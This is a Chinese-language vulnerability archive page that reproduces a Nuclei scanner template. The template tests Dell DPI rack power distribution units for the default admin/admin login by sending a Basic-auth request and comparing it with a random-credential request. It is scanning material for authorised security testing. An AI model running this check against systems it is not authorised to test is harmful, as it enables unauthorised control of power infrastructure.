---
title: 'dell-dpi-default-login: Dell DPI Remote Power Management - Default Login'
cve: ''
severity: 中危
type: ''
vendor: dell
product: Dell DPI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/dell-dpi-default-login.yaml
biupoc_url: https://poc.biu.life/ti/75SE0XLse5XHFh7e0v7MPkjDbJSr4mZjvAJPmvCUMa3N9Zqx_3AbCeepzJPx68mRmpzwyVZ0oaQBadvmtcSUC--jMk02REBmCA_eAxWwqbs1n4M8zmRN70s
references:
- https://s4e.io/tools/dell-dpi-remote-power-management-default-login-8061
- https://mygit.osfipin.com/release/128888642
- https://www.scribd.com/document/750003702/nykaa
---

# dell-dpi-default-login: Dell DPI Remote Power Management - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/75SE0XLse5XHFh7e0v7MPkjDbJSr4mZjvAJPmvCUMa3N9Zqx_3AbCeepzJPx68mRmpzwyVZ0oaQBadvmtcSUC--jMk02REBmCA_eAxWwqbs1n4M8zmRN70s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Dell DPI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Dell Metered Rack Power Distribution Unit uses a default username and password which is widely known, and any user could change the default password with access.

## PoC

```yaml
id: dell-dpi-default-login

info:
  name: Dell DPI Remote Power Management - Default Login
  author: megamansec
  severity: medium
  description: |
    The Dell Metered Rack Power Distribution Unit uses a default username and password which is widely known, and any user could change the default password with access.
  reference:
    - https://dl.dell.com/manuals/all-products/esuprt_ser_stor_net/esuprt_rack_infrastructure/dell-metered-pdu_user%27s%20guide3_en-us.pdf
  classification:
    cwe-id: CWE-798
  metadata:
    verified: false
    max-request: 2
    vendor: dell
    product: dpi
  tags: dell,dpi,rpm,default-login,vuln

variables:
  def_user: "admin"
  def_pass: "admin"
  str: "{{to_lower(rand_text_alpha(5))}}"

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /index2.html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(def_user + ':' + def_pass)}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - '!contains(body, "/index.html")'
          - 'contains_any(tolower(body), "<title>dell dpi remote power management", "title=\"dell dpi remote power management")'
        condition: and
        internal: true

  - raw:
      - |
        POST /index2.html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(str + ':' + str)}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 401'
          - 'contains(body, "Unauthorized")'
        condition: and
# digest: 490a00463044022060a04062cfd827dea60ed1fedb36945fbe452c4fbf917a2bb5de942a7626dc5302207e536e0a96b1889d56977dc11d9b179aa9e8669acd14e007ddeeabdbac03d2da:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dell-dpi-default-login-dell-dpi-remote-power-management-default-login.yaml`](../../pocs/2025/2025_dell-dpi-default-login-dell-dpi-remote-power-management-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/dell-dpi-default-login.yaml
- https://s4e.io/tools/dell-dpi-remote-power-management-default-login-8061
- https://mygit.osfipin.com/release/128888642
- https://www.scribd.com/document/750003702/nykaa
